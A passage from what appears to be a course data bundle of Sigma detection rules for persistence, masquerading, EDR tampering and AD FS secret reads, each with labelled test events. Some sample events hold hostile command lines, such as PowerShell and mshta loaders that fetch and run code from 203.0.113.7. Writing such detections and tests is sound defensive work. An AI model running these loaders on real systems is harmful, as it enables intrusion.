`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`command-lines-and-blocked-connections`,text:`Command lines and blocked connections`},title:`EDRSilencer command line`,rule:`title: EDRSilencer command line
logsource:
  product: windows
  category: process_creation
detection:
  selection_image:
    - Image|endswith: '\\EDRSilencer.exe'
    - OriginalFileName: 'EDRSilencer.exe'
  selection_verbs:
    CommandLine|endswith:
      - ' blockedr'
      - ' unblockall'
  condition: 1 of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The renamed tool blocks every agent it finds", "Image": "C:\\\\Users\\\\Public\\\\svchelper.exe", "OriginalFileName": "", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "C:\\\\Users\\\\Public\\\\svchelper.exe blockedr"},
  {"_expect": true, "_note": "The stock binary blocks one path", "Image": "C:\\\\Temp\\\\EDRSilencer.exe", "OriginalFileName": "EDRSilencer.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "EDRSilencer.exe block \\"C:\\\\Program Files\\\\Windows Defender Advanced Threat Protection\\\\MsSense.exe\\""},
  {"_expect": false, "_note": "An administrator dumps the WFP filters to filters.xml", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "netsh wfp show filters"}
]
`}],"deeper/launch-agents":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Launch item written by a shell or script tool`,rule:`title: Launch item written by a shell or script tool
id: 5a1d9e84-7c30-4f6b-8b2a-e6f40c7d1395
logsource:
  product: macos
  category: file_event
detection:
  selection_file:
    TargetFilename|contains:
      - '/Library/LaunchAgents/'
      - '/Library/LaunchDaemons/'
    TargetFilename|endswith: '.plist'
  selection_writer:
    - Image|endswith:
        - '/bash'
        - '/sh'
        - '/zsh'
        - '/dash'
        - '/cp'
        - '/mv'
        - '/cat'
        - '/tee'
        - '/ditto'
        - '/curl'
        - '/osascript'
        - '/perl'
        - '/ruby'
        - '/PlistBuddy'
    - Image|contains: '/python'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Contoso VPN and Homebrew launch items
logsource:
  product: macos
  category: file_event
filter:
  rules:
    - 5a1d9e84-7c30-4f6b-8b2a-e6f40c7d1395 # Launch item written by a shell or script tool
  selection_vpn:
    TargetFilename: '/Library/LaunchDaemons/com.contoso.vpn.plist'
    Image: '/bin/cp'
    User: 'root'
  selection_homebrew:
    TargetFilename|contains:
      - '/Library/LaunchAgents/homebrew.mxcl.'
      - '/Library/LaunchDaemons/homebrew.mxcl.'
    Image|startswith:
      - '/opt/homebrew/'
      - '/usr/local/Homebrew/'
    Image|endswith: '/ruby'
  condition: not 1 of selection_*
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A stealer's shell script writes an agent with Google's name", "Image": "/bin/zsh", "TargetFilename": "/Users/jdoe/Library/LaunchAgents/com.google.keystone.agent.plist", "User": "jdoe"},
  {"_expect": true, "_note": "A malicious package has Apple's installer put the file in place", "Image": "/System/Library/PrivateFrameworks/PackageKit.framework/Versions/A/Resources/shove", "TargetFilename": "/Library/LaunchDaemons/com.apple.syshelper.plist", "User": "root"},
  {"_expect": true, "_note": "A compiled implant registers itself", "Image": "/Users/jdoe/Library/Caches/updater", "TargetFilename": "/Users/jdoe/Library/LaunchAgents/com.apple.softwareupdate.helper.plist", "User": "jdoe"},
  {"_expect": false, "_note": "A chat client registers its own agent", "Image": "/Applications/Contoso Chat.app/Contents/MacOS/Contoso Chat", "TargetFilename": "/Users/jdoe/Library/LaunchAgents/com.contoso.chat.plist", "User": "jdoe"},
  {"_expect": false, "_note": "sudo brew services installs a daemon on an Intel Mac", "Image": "/usr/local/Homebrew/Library/Homebrew/vendor/portable-ruby/current/bin/ruby", "TargetFilename": "/Library/LaunchDaemons/homebrew.mxcl.dnsmasq.plist", "User": "root"},
  {"_expect": false, "_note": "The Contoso VPN package copies its daemon from a script", "Image": "/bin/cp", "TargetFilename": "/Library/LaunchDaemons/com.contoso.vpn.plist", "User": "root"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`borrowed-vendor-names`,text:`Borrowed vendor names`},title:`Launch item with an Apple name outside the system folder`,rule:`title: Launch item with an Apple name outside the system folder
logsource:
  product: macos
  category: file_event
detection:
  selection:
    TargetFilename|contains:
      - '/Library/LaunchAgents/com.apple.'
      - '/Library/LaunchDaemons/com.apple.'
    TargetFilename|endswith: '.plist'
  filter_main_apple:
    TargetFilename|startswith:
      - '/System/Library/'
      - '/Library/Apple/System/Library/'
  condition: selection and not 1 of filter_main_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An implant registers itself under an Apple name", "Image": "/Users/jdoe/Library/Caches/updater", "TargetFilename": "/Users/jdoe/Library/LaunchAgents/com.apple.softwareupdate.helper.plist", "User": "jdoe"},
  {"_expect": true, "_note": "A malicious package has Apple's installer put the file in place", "Image": "/System/Library/PrivateFrameworks/PackageKit.framework/Versions/A/Resources/shove", "TargetFilename": "/Library/LaunchDaemons/com.apple.syshelper.plist", "User": "root"},
  {"_expect": false, "_note": "A macOS update replaces a system agent", "Image": "/System/Library/PrivateFrameworks/PackageKit.framework/Versions/A/Resources/shove", "TargetFilename": "/System/Library/LaunchAgents/com.apple.Finder.plist", "User": "root"},
  {"_expect": false, "_note": "A chat client uses its own name", "Image": "/Applications/Contoso Chat.app/Contents/MacOS/Contoso Chat", "TargetFilename": "/Users/jdoe/Library/LaunchAgents/com.contoso.chat.plist", "User": "jdoe"}
]
`}],"deeper/run-keys":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Run key points at a user folder or script host`,rule:`title: Run key points at a user folder or script host
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\\CurrentVersion\\Run\\'
  selection_path:
    Details|contains:
      - '\\AppData\\'
      - '\\Temp\\'
      - '\\Users\\Public\\'
      - '\\ProgramData\\'
  selection_host:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'wscript'
      - 'rundll32'
  condition: selection_key and (selection_path or selection_host)
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`],events:`[
  {"_expect": true, "_note": "A dropper registers a payload in AppData under the user's Run key", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\invoice.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\OneDriveSync", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\odsync\\\\odsync.exe"},
  {"_expect": true, "_note": "An attacker sets a machine-wide RunOnce value that runs a remote HTA with mshta", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\Setup", "Details": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "An attacker stores a hidden PowerShell loader in the user's RunOnce key", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\Update", "Details": "powershell.exe -w hidden -nop -c iex(iwr http://203.0.113.7/s.ps1)"},
  {"_expect": true, "_note": "An attacker runs a VBScript from the Public folder through wscript at every logon", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Telemetry", "Details": "wscript.exe C:\\\\Users\\\\Public\\\\tm.vbs"},
  {"_expect": false, "_note": "The Contoso agent installer registers its tray app from Program Files", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\ContosoAgent", "Details": "\\"C:\\\\Program Files\\\\Contoso\\\\Agent\\\\tray.exe\\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-every-run-variant`,text:`Matching every Run variant`},title:`Run key points at a user folder or script host`,rule:`title: Run key points at a user folder or script host
id: 0f6c2a8e-3b5d-4e71-9a24-6d8c1e5b7f30
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains:
      - '\\CurrentVersion\\Run'
      - '\\CurrentVersion\\Policies\\Explorer\\Run'
  selection_path:
    Details|contains:
      - '\\AppData\\'
      - '\\Temp\\'
      - '\\Users\\Public\\'
      - '\\ProgramData\\'
      - '%AppData%'
      - '%Temp%'
  selection_host:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'wscript'
      - 'rundll32'
  condition: selection_key and (selection_path or selection_host)
level: high
`,pipelines:[],filters:[`title: Per-user Spotify autostart
logsource:
  product: windows
  category: registry_set
filter:
  rules:
    - 0f6c2a8e-3b5d-4e71-9a24-6d8c1e5b7f30 # Run key points at a user folder or script host
  selection:
    Image|endswith: '\\AppData\\Roaming\\Spotify\\Spotify.exe'
    TargetObject|endswith: '\\CurrentVersion\\Run\\Spotify'
    Details|endswith: 'Spotify.exe" --autostart --minimized'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A dropper registers a payload in AppData under the user's Run key", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\invoice.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\OneDriveSync", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\odsync\\\\odsync.exe"},
  {"_expect": true, "_note": "An attacker sets a machine-wide RunOnce value that runs a remote HTA with mshta", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\Setup", "Details": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "An attacker stores a hidden PowerShell loader in the user's RunOnce key", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\Update", "Details": "powershell.exe -w hidden -nop -c iex(iwr http://203.0.113.7/s.ps1)"},
  {"_expect": true, "_note": "An attacker stores an unexpanded AppData path so the folder name never appears", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Helper", "Details": "%AppData%\\\\hlp\\\\hlp.exe"},
  {"_expect": false, "_note": "The Contoso agent installer registers its tray app from Program Files", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\ContosoAgent", "Details": "\\"C:\\\\Program Files\\\\Contoso\\\\Agent\\\\tray.exe\\""},
  {"_expect": false, "_note": "Spotify, installed per user, registers itself to start minimised at logon", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Spotify\\\\Spotify.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Spotify", "Details": "\\"C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\Spotify\\\\Spotify.exe\\" --autostart --minimized"},
  {"_expect": true, "_note": "A dropper names its Run value Spotify to blend in with the real one", "EventType": "SetValue", "Image": "C:\\\\Users\\\\alice\\\\Downloads\\\\invoice.exe", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1104\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\Spotify", "Details": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\odsync\\\\odsync.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`runonce-prefixes-and-safe-mode`,text:`RunOnce prefixes and Safe Mode`},title:`RunOnce value forced to run in Safe Mode`,rule:`title: RunOnce value forced to run in Safe Mode
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|contains: '\\CurrentVersion\\RunOnce\\\\\\*'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Ransomware registers itself to run after the reboot into Safe Mode", "EventType": "SetValue", "Image": "C:\\\\Users\\\\Public\\\\svc.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\*SafeSvc", "Details": "C:\\\\Users\\\\Public\\\\svc.exe"},
  {"_expect": false, "_note": "An installer finishes its setup at the next logon", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\ContosoSetup", "Details": "\\"C:\\\\Program Files\\\\Contoso\\\\setup.exe\\" /finish"},
  {"_expect": false, "_note": "An installer keeps its value until the command succeeds", "EventType": "SetValue", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "TargetObject": "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce\\\\!ContosoCleanup", "Details": "\\"C:\\\\Program Files\\\\Contoso\\\\cleanup.exe\\""}
]
`}],"deeper/masquerading":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`names-folders-and-parents`,text:`Names, folders and parents`},title:`Svchost outside the system folders`,rule:`title: Svchost outside the system folders
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\svchost.exe'
  filter_main_system:
    Image|contains: '\\System32\\'
  condition: selection and not filter_main_system
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A cmd session starts a fake svchost.exe from the Windows Temp folder", "Image": "C:\\\\Windows\\\\Temp\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": true, "_note": "A user launches a fake svchost.exe from their roaming profile", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe"},
  {"_expect": false, "_note": "The service manager starts the real svchost.exe from System32", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\services.exe"},
  {"_expect": false, "_note": "The service manager starts the 32-bit svchost.exe from SysWOW64", "Image": "C:\\\\Windows\\\\SysWOW64\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\services.exe"},
  {"_expect": true, "_note": "A cmd session starts svchost.exe from a fake System32 folder in Public", "Image": "C:\\\\Users\\\\Public\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`anchoring-the-path`,text:`Anchoring the path`},title:`Svchost outside the system folders`,rule:`title: Svchost outside the system folders
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\svchost.exe'
  filter_main_system:
    Image|startswith:
      - 'C:\\Windows\\System32\\'
      - 'C:\\Windows\\SysWOW64\\'
  condition: selection and not filter_main_system
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A cmd session starts a fake svchost.exe from the Windows Temp folder", "Image": "C:\\\\Windows\\\\Temp\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": true, "_note": "A user launches a fake svchost.exe from their roaming profile", "Image": "C:\\\\Users\\\\alice\\\\AppData\\\\Roaming\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe"},
  {"_expect": false, "_note": "The service manager starts the real svchost.exe from System32", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\services.exe"},
  {"_expect": false, "_note": "The service manager starts the 32-bit svchost.exe from SysWOW64", "Image": "C:\\\\Windows\\\\SysWOW64\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\services.exe"},
  {"_expect": true, "_note": "A cmd session starts svchost.exe from a fake System32 folder in Public", "Image": "C:\\\\Users\\\\Public\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": false, "_note": "The service manager starts the real svchost, logged with a lower-case path", "Image": "c:\\\\windows\\\\system32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\services.exe"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`checking-the-parent`,text:`Checking the parent`},title:`Svchost with an unexpected parent`,rule:`title: Svchost with an unexpected parent
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\svchost.exe'
  filter_main_services:
    ParentImage: 'C:\\Windows\\System32\\services.exe'
  filter_main_defender:
    ParentImage|endswith: '\\MsMpEng.exe'
  condition: selection and not 1 of filter_main_*
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": false, "_note": "The service manager starts svchost.exe with a normal service group", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\services.exe", "CommandLine": "C:\\\\Windows\\\\system32\\\\svchost.exe -k netsvcs -p"},
  {"_expect": true, "_note": "A cmd session starts svchost.exe directly, which services.exe would normally do", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "svchost.exe"},
  {"_expect": true, "_note": "Word starts svchost.exe, which a document should never do", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "CommandLine": "svchost.exe -k LocalService"},
  {"_expect": false, "_note": "Microsoft Defender starts svchost.exe from its real platform folder", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\ProgramData\\\\Microsoft\\\\Windows Defender\\\\Platform\\\\4.18.24090.11-0\\\\MsMpEng.exe", "CommandLine": "svchost.exe"},
  {"_expect": true, "_note": "A fake MsMpEng.exe in the Public folder starts svchost.exe", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Users\\\\Public\\\\Windows Defender\\\\MsMpEng.exe", "CommandLine": "svchost.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`moving-defender-to-a-filter`,text:`Moving Defender to a filter`},title:`Svchost with an unexpected parent`,rule:`title: Svchost with an unexpected parent
id: 2c7e9f41-6a3b-4d5c-8e1f-9a0b1c2d3e4f
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\svchost.exe'
  filter_main_services:
    ParentImage: 'C:\\Windows\\System32\\services.exe'
  condition: selection and not filter_main_services
level: medium
`,pipelines:[],filters:[`title: Microsoft Defender starts system processes
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 2c7e9f41-6a3b-4d5c-8e1f-9a0b1c2d3e4f # Svchost with an unexpected parent
  selection:
    ParentImage|startswith:
      - 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\'
      - 'C:\\Program Files\\Windows Defender\\'
    ParentImage|endswith: '\\MsMpEng.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": false, "_note": "The service manager starts svchost.exe with a normal service group", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\services.exe", "CommandLine": "C:\\\\Windows\\\\system32\\\\svchost.exe -k netsvcs -p"},
  {"_expect": true, "_note": "A cmd session starts svchost.exe directly, which services.exe would normally do", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "svchost.exe"},
  {"_expect": true, "_note": "Word starts svchost.exe, which a document should never do", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "CommandLine": "svchost.exe -k LocalService"},
  {"_expect": false, "_note": "Microsoft Defender starts svchost.exe from its real platform folder", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\ProgramData\\\\Microsoft\\\\Windows Defender\\\\Platform\\\\4.18.24090.11-0\\\\MsMpEng.exe", "CommandLine": "svchost.exe"},
  {"_expect": true, "_note": "A fake MsMpEng.exe in the Public folder starts svchost.exe", "Image": "C:\\\\Windows\\\\System32\\\\svchost.exe", "ParentImage": "C:\\\\Users\\\\Public\\\\Windows Defender\\\\MsMpEng.exe", "CommandLine": "svchost.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`linux-kernel-threads`,text:`Linux kernel threads`},title:`Process started with a kernel thread name`,rule:`title: Process started with a kernel thread name
id: e07b5c38-1f9d-4a62-bc74-6d28a0f3195e
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|startswith: '['
    CommandLine|endswith: ']'
  filter_main_test:
    CommandLine|startswith: '[ '
  condition: selection and not filter_main_test
level: high
`,pipelines:[],filters:[`title: Splunk forwarder process names
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - e07b5c38-1f9d-4a62-bc74-6d28a0f3195e # Process started with a kernel thread name
  selection:
    Image|startswith: '/opt/splunkforwarder/bin/'
  condition: not selection
`],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker starts an implant with exec -a", "Image": "/var/tmp/.cache/upd", "ParentImage": "/usr/bin/bash", "CommandLine": "[kworker/0:1]", "User": "www-data"},
  {"_expect": true, "_note": "An attacker borrows a different thread name", "Image": "/dev/shm/x", "ParentImage": "/usr/bin/dash", "CommandLine": "[ksoftirqd/2]", "User": "root"},
  {"_expect": false, "_note": "A shell script calls the test program, whose name is an opening bracket", "Image": "/usr/bin/[", "ParentImage": "/usr/bin/dash", "CommandLine": "[ -f /etc/default/cron ]", "User": "root"},
  {"_expect": false, "_note": "Splunk's process runner puts brackets in its own command line", "Image": "/opt/splunkforwarder/bin/splunkd", "ParentImage": "/opt/splunkforwarder/bin/splunkd", "CommandLine": "[splunkd pid=2114] splunkd -p 8089 start [process-runner]", "User": "splunk"},
  {"_expect": true, "_note": "An attacker names the implant after Splunk's process runner", "Image": "/tmp/splunkd", "ParentImage": "/usr/bin/bash", "CommandLine": "[splunkd pid=2114] splunkd -p 8089 start [process-runner]", "User": "www-data"}
]
`}],"deeper/golden-saml":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`AD FS DKM container read`,rule:`title: AD FS DKM container read
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4662
    ObjectName|contains: 'CN=ADFS,CN=Microsoft,CN=Program Data'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`athena`],events:`[
  {"_expect": true, "_note": "An attacker running ADFSDump as adm_jdoe reads the DKM secret", "EventID": 4662, "ObjectServer": "DS", "SubjectUserName": "adm_jdoe", "SubjectDomainName": "CONTOSO", "ObjectType": "%{5cb41ed0-0e4c-11d0-a286-00aa003049e2}", "ObjectName": "%{3f6b8a5e-2c1d-4e7f-9a0b-6d5c4e3f2a1b}", "AccessMask": "0x10", "Properties": "%%7684 {8d3bca50-1d7e-11d0-a081-00aa006c33ed} {5cb41ed0-0e4c-11d0-a286-00aa003049e2}"},
  {"_expect": false, "_note": "The AD FS service account reads the DKM secret to decrypt its certificate", "EventID": 4662, "ObjectServer": "DS", "SubjectUserName": "gmsa-adfs$", "SubjectDomainName": "CONTOSO", "ObjectType": "%{5cb41ed0-0e4c-11d0-a286-00aa003049e2}", "ObjectName": "%{3f6b8a5e-2c1d-4e7f-9a0b-6d5c4e3f2a1b}", "AccessMask": "0x10", "Properties": "%%7684 {8d3bca50-1d7e-11d0-a081-00aa006c33ed} {5cb41ed0-0e4c-11d0-a286-00aa003049e2}"},
  {"_expect": false, "_note": "Outlook reads a user's photo from a user object", "EventID": 4662, "ObjectServer": "DS", "SubjectUserName": "jsmith", "SubjectDomainName": "CONTOSO", "ObjectType": "%{bf967aba-0de6-11d0-a285-00aa003049e2}", "ObjectName": "%{9a8b7c6d-5e4f-4a3b-8c2d-1e0f9a8b7c6d}", "AccessMask": "0x10", "Properties": "%%7684 {8d3bca50-1d7e-11d0-a081-00aa006c33ed} {bf967aba-0de6-11d0-a285-00aa003049e2}"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`AD FS DKM secret read`,rule:`title: AD FS DKM secret read
id: 6c1f0a3e-8b2d-4f5e-9a7c-2d4b6e8f0a13
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4662
    ObjectServer: DS
    ObjectType|contains: '5cb41ed0-0e4c-11d0-a286-00aa003049e2'
    Properties|contains: '8d3bca50-1d7e-11d0-a081-00aa006c33ed'
  condition: selection
level: high
`,pipelines:[],filters:[`title: AD FS service account reads the DKM secret
logsource:
  product: windows
  service: security
filter:
  rules:
    - 6c1f0a3e-8b2d-4f5e-9a7c-2d4b6e8f0a13 # AD FS DKM secret read
  adfs_service:
    SubjectUserName: gmsa-adfs$
  condition: not adfs_service
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`],events:`[
  {"_expect": true, "_note": "An attacker running ADFSDump as adm_jdoe reads the DKM secret", "EventID": 4662, "ObjectServer": "DS", "SubjectUserName": "adm_jdoe", "SubjectDomainName": "CONTOSO", "ObjectType": "%{5cb41ed0-0e4c-11d0-a286-00aa003049e2}", "ObjectName": "%{3f6b8a5e-2c1d-4e7f-9a0b-6d5c4e3f2a1b}", "AccessMask": "0x10", "Properties": "%%7684 {8d3bca50-1d7e-11d0-a081-00aa006c33ed} {5cb41ed0-0e4c-11d0-a286-00aa003049e2}"},
  {"_expect": false, "_note": "The AD FS service account reads the DKM secret to decrypt its certificate", "EventID": 4662, "ObjectServer": "DS", "SubjectUserName": "gmsa-adfs$", "SubjectDomainName": "CONTOSO", "ObjectType": "%{5cb41ed0-0e4c-11d0-a286-00aa003049e2}", "ObjectName": "%{3f6b8a5e-2c1d-4e7f-9a0b-6d5c4e3f2a1b}", "AccessMask": "0x10", "Properties": "%%7684 {8d3bca50-1d7e-11d0-a081-00aa006c33ed} {5cb41ed0-0e4c-11d0-a286-00aa003049e2}"},
